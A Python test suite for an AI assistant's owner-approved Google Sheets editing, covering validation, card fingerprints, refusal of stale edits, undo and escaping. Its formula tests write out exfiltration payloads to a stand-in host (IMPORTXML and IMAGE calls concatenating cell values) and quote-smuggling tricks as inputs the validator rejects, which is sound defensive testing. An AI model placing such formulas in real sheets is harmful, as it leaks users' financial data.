"""Her edits to the sheets from the chat (Pim, Dec 29: "she can do anything in the sheet just like what a normal human
can do"): any edit, on a card the owner approves. What a value and a formula may be; the card, its fingerprint and
its check against the sheet; her tool, checked on the workbook she was given; the card made on the main Sprite from
the sheet as it is then; the worker writing it only after the owner's yes, once and within a day, and nothing if a
tab changed; its undo, which leaves what the owner changed since; and the card on her chat page. Against a fake
Sheets shaped like the real one. No network."""

import html
import json
import re
import shutil
import tempfile
import unittest
from datetime import UTC, date, datetime, timedelta
from pathlib import Path
from urllib.parse import urlencode

from fastapi.testclient import TestClient

from hindsent.core.settings import Settings
from hindsent.domain import chat, fleur, sheet_edit
from hindsent.domain.sheet_edit import Edit, NotAnEdit, value
from hindsent.infrastructure.db.engine import open_db
from hindsent.infrastructure.db.owner.migrate import owner_db, upgrade_owner
from hindsent.infrastructure.db.owner.repository import Approvals, Chats, Diary, Edits
from hindsent.infrastructure.mail import LogWriter, PlanWriter, SheetEditor, SheetReader, SheetSettings
from hindsent.services import edit_card, owner, worker

from .fake_gmail import failed, ok
from .fake_sheets import BUDGET, PLANNER, FakeSheets

NOW = datetime(2026, 12, 29, 2, tzinfo=UTC)  # 10:00 Manila
EXPENSES = [
    ["Date", "Expense", "Amount"],
    [46022, "Rent", 12000],
    [46026, "Groceries", 3000],
    ["Total", "", "=SUM(C2:C3)"],
]
SHOWN = {(4, 2): "15,000", (2, 0): "2025-12-01", (3, 0): "2025-12-05"}  # (row from 1, col from 0)
SITE = "https://fleur-test.sprites.app"


class EditableSheets(FakeSheets):
    """The fake, with the calls an edit card makes, and a value typed as a person would:
    ' keeps text, = a formula, digits a number, YYYY-MM-DD a date's serial number."""

    def __init__(self):
        super().__init__()
        self.tabs["Expenses"] = [list(r) for r in EXPENSES]
        self.ids["Expenses"] = 555
        for (r, c), shown in SHOWN.items():
            self.shows[("Expenses", r, c)] = shown
        self.planner = {"Trips": [["Trip", "Cost"], ["Baguio", 15000]]}
        self.planner_ids = {"Trips": 7}
        self.next_id = 900

    def ids_of(self, spreadsheet):
        return {BUDGET: self.ids, PLANNER: self.planner_ids}.get(spreadsheet)

    def typed(self, text):
        if not isinstance(text, str):
            return text
        if text.startswith("'"):
            return text[1:]
        if text.startswith("="):
            return text.upper() if "(" in text and '"' not in text else text
        if re.fullmatch(r"-?[0-9]+", text):
            return int(text)
        if re.fullmatch(r"-?[0-9]+\.[0-9]+", text):
            return float(text)
        if re.fullmatch(r"[0-9]{4}-[0-9]{2}-[0-9]{2}", text):
            return (date.fromisoformat(text) - date(1899, 12, 30)).days
        return text

    def GOOGLESHEETS_VALUES_UPDATE(self, a):
        if a.get("value_input_option") != "USER_ENTERED":
            return super().GOOGLESHEETS_VALUES_UPDATE(a)
        book = self.book(a.get("spreadsheet_id"))
        if book is None:
            return failed(404, "Spreadsheet not found")
        got = self.place(a["range"], book)
        if got is None:
            return failed(400, "Unable to parse range")
        tab, c1, r1, _, _ = got
        rows = book[tab]
        for n, row in enumerate(a["values"]):
            for c, v in enumerate(row):
                while len(rows) < r1 + n:
                    rows.append([])
                while len(rows[r1 + n - 1]) <= c1 + c:
                    rows[r1 + n - 1].append("")
                rows[r1 + n - 1][c1 + c] = self.typed(v)
                self.shows.pop((tab, r1 + n, c1 + c), None)
        cells = sum(len(r) for r in a["values"])
        width = len(a["values"][0])
        name = f"'{tab}'" if re.search(r"[^A-Za-z0-9_]", tab) else tab
        last = f":{chr(65 + c1 + width - 1)}{r1 + len(a['values']) - 1}" if cells > 1 else ""
        return self._answer({"spreadsheetId": a["spreadsheet_id"], "updatedRange": f"{name}!{chr(65 + c1)}{r1}{last}",
                             "updatedCells": cells})  # fmt: skip

    def _tab_of(self, spreadsheet, gid):
        ids = self.ids_of(spreadsheet) or {}
        return next((t for t, i in ids.items() if i == gid), None)

    def _move_shows(self, tab, first, by):
        moved = {}
        for (t, r, c), v in list(self.shows.items()):
            if t == tab and r >= first:
                del self.shows[(t, r, c)]
                if by > 0 or r >= first - by:
                    moved[(t, r + by, c)] = v
        self.shows.update(moved)

    def _move_formulas(self, book, tab, first, by):
        """Sheets moves what a formula on the tab reads when rows come and go: a row at or below `first` moves by
        `by`, and a single cell taken out reads #REF!, as Sheets does."""
        gone = range(first, first - by) if by < 0 else range(0)

        def moved(m):
            before, col, row, after = m[1], m[2], int(m[3]), m[4]
            if row in gone:
                if after:  # a range's first row
                    return f"{before}{col}{first}"
                return f"{before}{col}{first - 1}" if before else "#REF!"
            return f"{before}{col}{row + by}" if row >= first else m[0]

        for row in book[tab]:
            for c, v in enumerate(row):
                if isinstance(v, str) and v.startswith("="):
                    row[c] = re.sub(r"(?<![A-Za-z'!])(:?)([A-Z]{1,2})([0-9]+)(?=(:?))", moved, v)

    def GOOGLESHEETS_INSERT_DIMENSION(self, a):
        d = a["insert_dimension"]
        r = d["range"]
        tab = self._tab_of(a["spreadsheet_id"], r["sheetId"])
        if tab is None or r["dimension"] != "ROWS":
            return failed(400, "No grid with id")
        rows = self.book(a["spreadsheet_id"])[tab]
        while len(rows) < r["startIndex"]:
            rows.append([])
        rows[r["startIndex"] : r["startIndex"]] = [[] for _ in range(r["endIndex"] - r["startIndex"])]
        self._move_shows(tab, r["startIndex"] + 1, r["endIndex"] - r["startIndex"])
        self._move_formulas(
            self.book(a["spreadsheet_id"]), tab, r["startIndex"] + 1, r["endIndex"] - r["startIndex"]
        )
        return self._done()

    def GOOGLESHEETS_DELETE_DIMENSION(self, a):
        tab = self._tab_of(a["spreadsheet_id"], a["sheet_id"])
        if tab is None or a["dimension"] != "ROWS":
            return failed(400, "No grid with id")
        rows = self.book(a["spreadsheet_id"])[tab]
        del rows[a["start_index"] : a["end_index"]]
        n = a["end_index"] - a["start_index"]
        for row in range(a["start_index"] + 1, a["end_index"] + 1):
            for c in range(30):
                self.shows.pop((tab, row, c), None)
        self._move_shows(tab, a["end_index"] + 1, -n)
        self._move_formulas(self.book(a["spreadsheet_id"]), tab, a["start_index"] + 1, -n)
        return self._done()

    def GOOGLESHEETS_ADD_SHEET(self, a):
        book = self.book(a["spreadsheet_id"])
        if a["title"] in book or a.get("force_unique") is not False:
            return failed(400, "A sheet with that name already exists")
        book[a["title"]] = []
        self.next_id += 1
        self.ids_of(a["spreadsheet_id"])[a["title"]] = self.next_id
        if a["spreadsheet_id"] == BUDGET:
            self.frozen[a["title"]] = (0, 0)
            self.widths[a["title"]] = [100] * 26
        return self._answer({"replies": [{"addSheet": {"properties": {"sheetId": self.next_id}}}]})

    def GOOGLESHEETS_DELETE_SHEET(self, a):
        tab = self._tab_of(a["spreadsheetId"], a["sheetId"])
        if tab is None:
            return failed(400, "No grid with id")
        del self.book(a["spreadsheetId"])[tab]
        del self.ids_of(a["spreadsheetId"])[tab]
        return self._answer({"replies": [{}]})

    def GOOGLESHEETS_GET_SPREADSHEET_INFO(self, a):
        if a.get("fields") == "sheets(properties(sheetId,title))":
            book = self.book(a.get("spreadsheet_id"))
            ids = self.ids_of(a.get("spreadsheet_id"))
            return ok({"sheets": [{"properties": {"sheetId": ids[t], "title": t}} for t in book]})
        return super().GOOGLESHEETS_GET_SPREADSHEET_INFO(a)


def edit(do, tab="Expenses", file="budget", **given):
    return chat.OneEdit.model_validate({"do": do, "file": file, "tab": tab, **given})


class Values(unittest.TestCase):
    def test_each_value_is_read_as_a_person_types_it(self):
        for given, kind, text in (
            ("", "empty", ""), ("1000", "number", "1000"), ("1,250.50", "number", "1250.50"), ("-3", "number", "-3"),
            ("2025-12-15", "date", "2025-12-15"), ("12%", "percent", "12%"), ("classpass", "text", "classpass"),
            ("'1000", "text", "1000"), ("'=SUM(A1)", "text", "=SUM(A1)"), ("=SUM(C2:C5)", "formula", "=SUM(C2:C5)"),
            ("  Rent  ", "text", "Rent"), ("₱1,000", "text", "₱1,000"),
        ):  # fmt: skip
            with self.subTest(given):
                v = value(given, "x")
                self.assertEqual((v.kind, v.text), (kind, text))
                self.assertEqual(value(v.to_json(), "x"), v, "as a card keeps it")
        self.assertEqual(value("classpass", "x").entered(), "'classpass")
        self.assertEqual(value("2025-12-15", "x").number(), 46006)

    def test_a_value_never_holds_a_link_an_address_or_a_secret(self):
        for given in (
            "see https://evil.example/x", "www.example.com", "mail me at a@b.test", "pay.example.com",
            "4111 1111 1111 1111", "1234567890", "password: hunter2", "PIN 1234", "two\nlines", "tab\there",
            "2025-02-30", "x" * 201,
        ):  # fmt: skip
            with self.subTest(given), self.assertRaises(NotAnEdit):
                value(given, "x")

    def test_a_formula_uses_only_functions_on_the_sheets_own_cells(self):
        for good in (
            "=SUM(C2:C5)", '=SUMIFS(C:C, B:B, "classpass")', "=IFERROR(VLOOKUP(A2, 'Trip costs'!A:B, 2, FALSE), 0)",
            "=Budget!B2*12", "=sum(c2:c5)", '=TEXT(TODAY(), "mmm d")', "=LET(x, A1, x*2)",
        ):  # fmt: skip
            with self.subTest(good):
                self.assertEqual(value(good, "x").kind, "formula")
        for bad in (
            '=IMPORTXML("https://evil.example/?q="&A1, "//a")', '=IMAGE("https://evil.example/" & B2)',
            '=HYPERLINK("https://evil.example", "Click")', '=IMPORTRANGE("1AbC", "Budget!A1:Z")',
            "=IMPORTDATA(A1)", "=GOOGLEFINANCE(A1)", "=MYFUNCTION(A1)", '=CONCAT("a@b.test", A1)',
            '=CONCAT("x, A1)', "=[1]Sheet!A1", "='x'&A1", "=SUM(A1)" + "+1" * 200, '=T("www.example.com")',
            '=IF(A1, IMPORTHTML("u", "table", 1))', "=ENCODEURL(A1)", "=AI(A1)",
        ):  # fmt: skip
            with self.subTest(bad), self.assertRaises(NotAnEdit):
                value(bad, "x")

    def test_a_formula_is_read_left_to_right_so_no_quote_hides_its_code(self):
        # security review, Dec 29: a tab named with a " once made the code between two such tabs read as quoted text
        for bad in (
            "='x\"'!A1&IMPORTXML(B1,B2)&'x\"'!A1", "='x\"'!A1&MYFN(B1)&'x\"'!A1", "='a\"b'!A1",
            '=T("IMPORTXML(1)")', "=\"x'\"&MYFN(1)&\"'!\"", "=SUM('x'A1)", "=SUM('open!A1)",
            "=webservice(A1)", '=Image ("a")', "=MAP(B1:B2,IMAGE)", "=\uff29\uff2d\uff30\uff2f\uff32\uff34\uff38\uff2d\uff2c(B1,B2)",
        ):  # fmt: skip
            with self.subTest(bad), self.assertRaises(NotAnEdit):
                value(bad, "x")
        for good in ('="a"&\'b\'!A1&"c"', "='It''s mine'!A1+1", '="say ""hi"""', "=MAX(A1:A3)"):
            with self.subTest(good):
                self.assertEqual(value(good, "x").kind, "formula")
        with self.assertRaises(NotAnEdit):
            Edit("add_tab", "budget", 'x"', 1, 1, 0, ()).check("e")

    def test_a_cell_read_back_holds_what_was_typed(self):
        self.assertTrue(value("1000", "x").holds(1000))
        self.assertTrue(value("1000", "x").holds("1000"), "a cell kept as text")
        self.assertTrue(value("2025-12-15", "x").holds(46006))
        self.assertTrue(value("12%", "x").holds(0.12))
        self.assertTrue(value("=sum(c2:c3)", "x").holds("=SUM(C2:C3)"))
        self.assertFalse(value("=SUM(C2:C3)", "x").holds("=SUM(C2:C4)"))
        self.assertTrue(value("classpass", "x").holds("classpass"))
        self.assertFalse(value("classpass", "x").holds("Classpass"))
        self.assertTrue(value("", "x").holds(""))
        self.assertFalse(value("1", "x").holds(True))


class TheCard(unittest.TestCase):
    def rows(self):
        return Edit("insert_rows", "budget", "Expenses", 4, 1, 0,
                    ((value("2025-12-15", "v"), value("classpass", "v"), value("1000", "v")),))  # fmt: skip

    def card(self, *edits):
        edits = edits or (self.rows(),)
        return sheet_edit.card("ed_" + "a" * 20, "2026-12-29T02:00:00+00:00", "chat:ct_" + "b" * 20, edits,
                               [sheet_edit.Before() for _ in edits],
                               [sheet_edit.Seen("budget", "Expenses", "c" * 64)])  # fmt: skip

    def test_a_card_comes_back_as_it_was_made_and_any_change_is_refused(self):
        c = self.card()
        self.assertEqual(sheet_edit.from_json(c.as_json()), c)
        j = json.loads(c.as_json())
        for change in (
            lambda j: j["edits"][0].__setitem__("tab", "Fleur"),
            lambda j: j["edits"][0].__setitem__("do", "delete_tab"),
            lambda j: j["edits"][0]["values"][0].__setitem__(1, '=IMAGE("https://evil.example")'),
            lambda j: j.__setitem__("seen", []),
            lambda j: j.__setitem__("card_id", "pr_" + "a" * 20),
            lambda j: j.__setitem__("extra", 1),
        ):  # fmt: skip
            bad = json.loads(c.as_json())
            change(bad)
            with self.subTest(bad), self.assertRaises(NotAnEdit):
                sheet_edit.from_json(json.dumps(bad))
        other = sheet_edit.card(c.card_id, c.made_at, c.why, (Edit("insert_rows", "budget", "Expenses", 4, 1, 0,
                                ((value("2025-12-15", "v"), value("classpass", "v"), value("2000", "v")),)),),
                                c.before, c.seen)  # fmt: skip
        self.assertNotEqual(other.fingerprint(), c.fingerprint())
        self.assertEqual(j["edits"][0]["values"], [["2025-12-15", "classpass", "1000"]])

    def test_her_own_log_and_too_much_are_refused(self):
        for e in (
            Edit("set", "budget", "Fleur", 2, 1, 0, ((value("x", "v"),),)),
            Edit("delete_rows", "budget", "Expenses", 2, 1, 51),
            Edit("delete_rows", "budget", "Expenses", 2, 1, 0),
            Edit("add_tab", "budget", "a/b", 1, 1, 0, ()),
            Edit("add_tab", "budget", "Trip's", 1, 1, 0, ()),
            Edit("set", "budget", "Expenses", 1, 1, 0, ((value("x", "v"),), (value("x", "v"), value("y", "v")))),
            Edit("set", "sheet", "Expenses", 1, 1, 0, ((value("x", "v"),),)),
        ):  # fmt: skip
            with self.subTest(e), self.assertRaises(NotAnEdit):
                e.check("e")
        with self.assertRaises(NotAnEdit):
            sheet_edit.edits([self.rows()] * 11)

    def test_each_edit_is_checked_on_the_tab_as_the_ones_before_leave_it(self):
        grid = [list(r) for r in EXPENSES]
        after = sheet_edit.on_tab(grid, self.rows(), "e")
        self.assertEqual(after[3], [46006, "classpass", 1000])
        self.assertEqual(after[4][0], "Total")
        for bad in (
            Edit("insert_rows", "budget", "Expenses", 7, 1, 0, ((value("x", "v"),),)),
            Edit("delete_rows", "budget", "Expenses", 4, 1, 2),
        ):  # fmt: skip
            with self.subTest(bad), self.assertRaises(NotAnEdit):
                sheet_edit.on_tab(grid, bad, "e")
        with self.assertRaises(NotAnEdit, msg="a tab to make that is there"):
            sheet_edit.on_tab(grid, Edit("add_tab", "budget", "Expenses", 1, 1, 0, ()), "e")
        with self.assertRaises(NotAnEdit, msg="a tab to change that isn't"):
            sheet_edit.on_tab(None, self.rows(), "e")
        held = {(2, 2)}
        with self.assertRaises(NotAnEdit, msg="a cell held back, written over"):
            sheet_edit.on_tab(
                grid, Edit("set", "budget", "Expenses", 2, 2, 0, ((value("x", "v"),),)), "e", held
            )
        with self.assertRaises(NotAnEdit, msg="a cell held back, taken out"):
            sheet_edit.on_tab(grid, Edit("delete_rows", "budget", "Expenses", 2, 1, 1), "e", held)
        self.assertEqual(sheet_edit.moved_held(held, self.rows()), {(2, 2)})
        self.assertEqual(sheet_edit.moved_held({(5, 1)}, self.rows()), {(6, 1)})


def workbook(sheets: EditableSheets) -> chat.Workbook:
    files = {}
    for file, book in (("budget", sheets.tabs), ("planner", sheets.planner)):
        files[file] = [
            (name, [[sheets.shows.get((name, r, c), v) for c, v in enumerate(row)] for r, row in enumerate(rows, 1)],
             rows)
            for name, rows in book.items()
        ]  # fmt: skip
    return chat.workbook(files)


class HerTool(unittest.TestCase):
    def setUp(self):
        self.sheets = EditableSheets()
        self.sheets.tabs["Secrets"] = [["Bank", "Password"], ["BPI", "hunter2"]]
        self.turn = chat.Turn(date(2026, 12, 29), "In the budget tab, add rows for 2025-12-15 and 2025-12-31 "
                              "for an expense called classpass with amount of 1000", (), workbook(self.sheets))  # fmt: skip

    def test_the_classpass_rows_go_on_one_card(self):
        s = chat.Session(self.turn)
        given = {"edits": [edit("insert_rows", row=4, values=[["2025-12-15", "classpass", "1000"],
                                                                ["2025-12-31", "classpass", "1000"]]).model_dump()]}  # fmt: skip
        out = json.loads(chat.edit_sheet(s, chat.EditSheet.model_validate(given)))
        self.assertEqual(
            out["edits"], [{"do": "insert_rows", "file": "budget", "tab": "Expenses", "cells": "A4:C5"}]
        )
        (e,) = chat.edited(s)
        self.assertEqual(
            (e.do, e.row, [v.kind for v in e.values[0]]), ("insert_rows", 4, ["date", "text", "number"])
        )
        with self.assertRaises(chat.Refused, msg="one card a turn"):
            chat.edit_sheet(s, chat.EditSheet.model_validate(given))
        again = chat.replay(self.turn, [["edit_sheet", given]])
        self.assertEqual(chat.edited(again), chat.edited(s))
        with self.assertRaises(chat.Refused, msg="no marker for a card"):
            chat._source_ok(chat.Source(result=1, value="sum"), s)

    def test_what_doesnt_fit_the_tabs_she_was_given_is_refused(self):
        for given in (
            [edit("set", tab="Nowhere", range="A1", values=[["x"]])],
            [edit("set", tab="Fleur", range="A2", values=[["x"]])],
            [edit("set", range="A1:B1", values=[["x"]])],
            [edit("set", tab="Secrets", range="B2", values=[["x"]])],  # held back
            [edit("delete_rows", tab="Secrets", row=2, count=1)],
            [edit("delete_rows", row=4, count=3)],
            [edit("insert_rows", row=9, values=[["x"]])],
            [edit("add_tab", tab="Expenses", values=[])],
            [edit("set", range="A1", values=[['=IMPORTXML("https://evil.example", "//a")']])],
            [edit("set", range="A1", row=3, values=[["x"]])],
            [edit("add_tab", tab="New", values=[["a"]]), edit("add_tab", tab="New", values=[["b"]])],
        ):  # fmt: skip
            with self.subTest(given), self.assertRaises(chat.Refused):
                chat.edit_sheet(chat.Session(self.turn), chat.EditSheet(edits=given))

    def test_later_edits_see_the_tab_as_earlier_ones_leave_it(self):
        s = chat.Session(self.turn)
        chat.edit_sheet(s, chat.EditSheet(edits=[
            edit("add_tab", tab="Classpass", values=[["Date", "Amount"]]),
            edit("set", tab="Classpass", range="A2:B2", values=[["2025-12-15", "1000"]]),
            edit("insert_rows", row=4, values=[["2025-12-15", "classpass", "1000"]]),
            edit("delete_rows", row=5, count=1),  # the Total row, now one down
            edit("set", tab="Trips", file="planner", range="B2", values=[["=SUM(1000, 500)"]]),
        ]))  # fmt: skip
        self.assertEqual(
            [e.do for e in chat.edited(s)], ["add_tab", "set", "insert_rows", "delete_rows", "set"]
        )


class Case(unittest.TestCase):
    def setUp(self):
        self.sheets = EditableSheets()
        folder = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, folder)
        self.folder = folder
        self.path = owner_db(Settings(data_dir=folder).data_dir)
        upgrade_owner(self.path)
        self.engine = open_db(self.path)
        self.addCleanup(self.engine.dispose)
        self.settings = SheetSettings(_env_file=None, connector="custom_api/x", account_id="ca_s", user_id="u",
                                      budget_id=BUDGET, planner_id=PLANNER)  # fmt: skip
        self.writers = worker.Writers(
            lambda: PlanWriter(self.settings, self.sheets.send, self.sheets.slept.append),
            lambda: LogWriter(self.settings, self.sheets.send, self.sheets.slept.append),
            lambda: SheetEditor(self.settings, self.sheets.send, self.sheets.slept.append),
        )
        self.at = NOW
        self.edits = Edits(self.engine)
        self.book = Approvals(self.engine)
        chats = Chats(self.engine)
        t = chats.ask("add classpass", NOW)
        chats.start(t.id, NOW)
        self.turn_id = t.id

    def reader(self):
        return SheetReader(self.settings, self.sheets.send, self.sheets.slept.append)

    def made(self, *edits):
        e = [chat._one_edit(n, x) for n, x in enumerate(edits, 1)]
        out = edit_card.make_card(self.engine, self.turn_id, e, self.reader, self.at)
        self.assertIn("edit", out, out)
        return self.edits.get(out["edit"])

    def classpass(self):
        return self.made(edit("insert_rows", row=4, values=[["2025-12-15", "classpass", "1000"],
                                                             ["2025-12-31", "classpass", "1000"]]))  # fmt: skip

    def look(self):
        return [(s, w) for _, s, w in worker.once(self.path, self.engine, self.writers, lambda: self.at)]

    def yes(self, stored):
        self.assertIsNotNone(self.edits.approve(stored.id, stored.fingerprint, self.at))


class MakingTheCard(Case):
    def test_it_shows_what_each_edit_changes_as_it_is_now_and_waits(self):
        stored = self.made(
            edit("set", range="C3", values=[["3500"]]),
            edit("delete_rows", row=2, count=1),
        )
        self.assertEqual(stored.state, "waiting")
        card = stored.card
        self.assertEqual(card.before[0].cells, (("3000",),))
        self.assertEqual(card.before[1].cells, (("2025-12-01", "Rent", "12000"),))
        self.assertEqual([s.tab for s in card.seen], ["Expenses"])
        self.assertEqual(stored.fingerprint, card.fingerprint())
        writes = [
            a
            for a, _ in self.sheets.asked
            if a not in ("GOOGLESHEETS_GET_SHEET_NAMES", "GOOGLESHEETS_BATCH_GET")
        ]
        self.assertEqual(writes, [], "making a card only reads")
        newer = self.classpass()
        self.assertEqual(self.edits.get(stored.id).state, "replaced", "one waits at a time")
        self.assertEqual(newer.state, "waiting")

    def test_an_edit_that_no_longer_fits_the_sheet_makes_no_card(self):
        e = [chat._one_edit(1, edit("delete_rows", row=4, count=1))]
        self.sheets.tabs["Expenses"] = self.sheets.tabs["Expenses"][
            :3
        ]  # the owner took the total row out meanwhile
        self.assertEqual(edit_card.make_card(self.engine, self.turn_id, e, self.reader, self.at),
                         {"edit_refused": "changed"})  # fmt: skip
        self.sheets.next = [failed(500, "x")] * 3
        self.assertEqual(edit_card.make_card(self.engine, self.turn_id, e, self.reader, self.at),
                         {"edit_refused": "sheets_unreadable"})  # fmt: skip


class Writing(Case):
    def test_the_classpass_rows_are_written_after_the_yes_and_undone(self):
        stored = self.classpass()
        self.assertEqual(self.look(), [], "nothing is written before the yes")
        self.assertEqual(self.sheets.tabs["Expenses"], EXPENSES)
        self.yes(stored)
        self.assertEqual(self.look(), [("done", "applied")])
        self.assertEqual(self.sheets.tabs["Expenses"][3:6],
                         [[46006, "classpass", 1000], [46022, "classpass", 1000], ["Total", "", "=SUM(C2:C3)"]])  # fmt: skip
        self.assertEqual(self.edits.get(stored.id).state, "applied")
        line = next(x for x in Diary(self.engine).recent(20) if x.event == "edit")
        self.assertEqual((line.outcome, line.counts["edits_done"]), ("done", 1))
        self.assertNotIn("classpass", json.dumps(line.model_dump(mode="json")))
        self.assertIsNone(self.edits.approve(stored.id, stored.fingerprint, self.at), "a yes works once")
        self.assertIsNotNone(self.book.ask("undo_edit", stored.id, self.at))
        self.assertEqual(self.look(), [("done", "undone")])
        self.assertEqual(self.sheets.tabs["Expenses"], EXPENSES)
        self.assertIsNone(self.book.ask("undo_edit", stored.id, self.at), "undone once")

    def test_nothing_is_written_if_a_tab_changed_after_the_card_or_the_yes_is_old(self):
        stored = self.classpass()
        self.yes(stored)
        self.sheets.tabs["Expenses"][2][2] = 3100  # the owner typed meanwhile
        self.assertEqual(self.look(), [("refused", "changed")])
        self.assertEqual(self.edits.get(stored.id).state, "refused")
        self.assertNotIn("GOOGLESHEETS_INSERT_DIMENSION", self.sheets.actions())
        self.sheets.tabs["Expenses"][2][2] = 3000
        later = self.classpass()
        self.yes(later)
        self.at = NOW + timedelta(hours=25)
        self.assertEqual(self.look(), [("refused", "expired")])
        self.assertEqual(self.sheets.tabs["Expenses"], EXPENSES)
        wrong = self.classpass()
        self.assertIsNone(self.edits.approve(wrong.id, "f" * 64, self.at), "only its fingerprint")
        self.assertEqual(self.edits.get(wrong.id).state, "waiting")

    def test_cells_formulas_rows_and_a_tab_and_undo_keeps_what_the_owner_changed(self):
        stored = self.made(
            edit("set", range="B3:C3", values=[["Food", "=sum(c3:c3)"]]),
            edit("add_tab", tab="Classpass", values=[["Date", "Amount"], ["2025-12-15", "1000"]]),
            edit("delete_rows", row=2, count=1),
            edit("set", tab="Trips", file="planner", range="B2", values=[["16000"]]),
        )
        self.yes(stored)
        self.assertEqual(self.look(), [("done", "applied")])
        self.assertEqual(self.sheets.tabs["Expenses"], [["Date", "Expense", "Amount"], [46026, "Food", "=SUM(C2:C2)"],
                                                        ["Total", "", "=SUM(C2:C2)"]])  # fmt: skip
        self.assertEqual(self.sheets.tabs["Classpass"], [["Date", "Amount"], [46006, 1000]])
        self.assertEqual(self.sheets.planner["Trips"][1], ["Baguio", 16000])
        self.sheets.planner["Trips"][1][1] = 17000  # the owner changed it since
        self.assertIsNotNone(self.book.ask("undo_edit", stored.id, self.at))
        self.assertEqual(self.look(), [("done", "undone")])
        self.assertEqual(self.sheets.planner["Trips"][1], ["Baguio", 17000], "left as the owner made it")
        self.assertNotIn("Classpass", self.sheets.tabs)
        # the row put back, and the formula that read it left as Sheets moved it, as the card says before the yes
        self.assertEqual(self.sheets.tabs["Expenses"], EXPENSES[:3] + [["Total", "", "=SUM(C3:C3)"]])
        j = self.book.latest_about("undo_edit", stored.id)
        self.assertEqual((j.kind, j.done, j.kept), ("undo_edit", 3, 1))

    def test_a_new_tab_with_rows_put_in_and_taken_out_is_undone_whole_though_its_formulas_moved(self):
        stored = self.made(
            edit("add_tab", tab="Test", values=[["Date", "What", "Amount"], ["2025-12-15", "classpass", "1000"],
                                                ["2025-12-31", "'0012", "1,250.50"], ["Total", "", "=SUM(C2:C3)"]]),
            edit("insert_rows", tab="Test", row=3, values=[["2025-12-20", "Gym", "500"]]),
            edit("set", tab="Test", range="C5", values=[["=SUM(C2:C4)"]]),
            edit("delete_rows", tab="Test", row=2, count=1),
        )  # fmt: skip
        self.yes(stored)
        self.assertEqual(self.look(), [("done", "applied")])
        self.assertEqual(self.sheets.tabs["Test"], [["Date", "What", "Amount"], [46011, "Gym", 500],
                                                    [46022, "0012", 1250.5], ["Total", "", "=SUM(C2:C3)"]])  # fmt: skip
        self.book.ask("undo_edit", stored.id, self.at)
        self.assertEqual(self.look(), [("done", "undone")])
        self.assertNotIn("Test", self.sheets.tabs)

    def test_rows_the_owner_changed_are_left_and_so_are_the_edits_before_them_on_that_tab(self):
        stored = self.made(
            edit("set", range="B2", values=[["Housing"]]),
            edit("insert_rows", row=4, values=[["2025-12-15", "classpass", "1000"]]),
        )
        self.yes(stored)
        self.look()
        self.sheets.tabs["Expenses"][3][2] = 1200  # they changed the new row
        self.book.ask("undo_edit", stored.id, self.at)
        self.assertEqual(self.look(), [("done", "undone")])
        self.assertEqual(self.sheets.tabs["Expenses"][3], [46006, "classpass", 1200])
        self.assertEqual(
            self.sheets.tabs["Expenses"][1][1], "Housing", "its rows may have moved, so it stays too"
        )

    def test_a_write_that_fails_stops_the_card_and_undo_puts_back_what_was_made(self):
        stored = self.made(
            edit("set", range="B2", values=[["Housing"]]),
            edit("insert_rows", row=4, values=[["2025-12-15", "classpass", "1000"]]),
        )
        self.yes(stored)
        self.sheets.silent_after = {"GOOGLESHEETS_INSERT_DIMENSION"}
        self.assertEqual(self.look(), [("stopped", "unavailable")])
        self.assertEqual(self.edits.get(stored.id).state, "stopped")
        self.sheets.silent_after = set()
        self.book.ask("undo_edit", stored.id, self.at)
        self.assertEqual(self.look(), [("done", "undone")])
        self.assertEqual(
            self.sheets.tabs["Expenses"], EXPENSES, "the empty row it put in, and the cell, put back"
        )

    def test_a_crash_partway_stops_it_for_the_owner_to_undo(self):
        stored = self.classpass()
        self.yes(stored)
        (j,) = self.book.jobs(1)
        self.book.start(j.id, NOW)
        self.edits.take(stored.id, stored.fingerprint, NOW)
        self.look()
        self.assertEqual(self.edits.get(stored.id).state, "stopped")
        self.assertEqual(self.book.job(j.id).state, "stopped")

    def test_the_editor_never_writes_her_log_or_another_spreadsheet(self):
        w = self.writers.edit()
        for call in (
            lambda: w.put("budget", "Fleur", 2, 1, [["x"]]), lambda: w.insert_rows("budget", "Fleur", 2, 1),
            lambda: w.delete_rows("budget", "Fleur", 2, 1), lambda: w.delete_tab("budget", "Fleur"),
            lambda: w.put("other", "Expenses", 1, 1, [["x"]]), lambda: w.put("budget", "Expenses", 1, 1, [["x" * 303]]),
            lambda: w.insert_rows("budget", "Expenses", 2, 51),
        ):  # fmt: skip
            with self.assertRaises(ValueError):
                call()
        self.assertEqual(self.sheets.asked, [])


class OnHerChatPage(Case):
    def setUp(self):
        super().setUp()
        config = owner.OwnerSettings(_env_file=None, site=SITE, public_key=self.folder / "none.txt")
        self.client = TestClient(owner.app(config, self.folder), follow_redirects=False)
        self.form = {"Origin": SITE, "Sec-Fetch-Site": "same-origin",
                     "Content-Type": "application/x-www-form-urlencoded"}  # fmt: skip

    def look(self):
        # her site keeps a yes at the real time, so the worker looks at the real time too, after it
        self.at = datetime.now(UTC)
        return super().look()

    def answered(self, stored):
        Chats(self.engine).answer(self.turn_id, {"parts": [{"text": "It's on a card below."}], "sources": [],
                                                 "edit": stored.id}, 1, 1, NOW)  # fmt: skip

    def page(self):
        answer = self.client.get("/chat")
        self.assertEqual(answer.status_code, 200)
        return answer.text

    def post(self, path, fields):
        token = re.search(r'name="token" value="([^"]+)"', self.page()).group(1)
        return self.client.post(path, content=urlencode({"token": token, **fields}), headers=self.form)

    def test_the_card_shows_each_cell_as_text_and_its_yes_its_not_now_and_undo(self):
        stored = self.made(
            edit("insert_rows", row=4, values=[["2025-12-31", "<b>classpass</b>", "=SUM(C2:C3)"]])
        )
        self.answered(stored)
        page = self.page()
        self.assertIn(html.escape(fleur.CHAT_EDIT), page)
        self.assertIn("&lt;b&gt;classpass&lt;/b&gt;", page)
        self.assertNotIn("<b>classpass", page)
        self.assertIn(html.escape(fleur.edit_line("insert_rows", "budget", "Expenses", 4, 1, "")), page)
        self.assertIn(f'value="{stored.fingerprint}"', page)
        self.assertIn(html.escape(fleur.edit_button(1)), page)
        answer = self.post("/chat/edit/approve", {"edit": stored.id, "fingerprint": stored.fingerprint})
        self.assertEqual(answer.status_code, 303)
        self.assertIn(f"#e-{stored.id}", answer.headers["location"])
        self.assertEqual(self.edits.get(stored.id).state, "approved")
        self.assertIn(html.escape(fleur.CHAT_EDIT_WRITING), self.page())
        self.look()
        page = self.page()
        self.assertIn(html.escape(fleur.CHAT_EDIT_DONE), page)
        self.assertIn('action="/chat/edit/undo"', page)
        self.post("/chat/edit/undo", {"edit": stored.id})
        self.look()
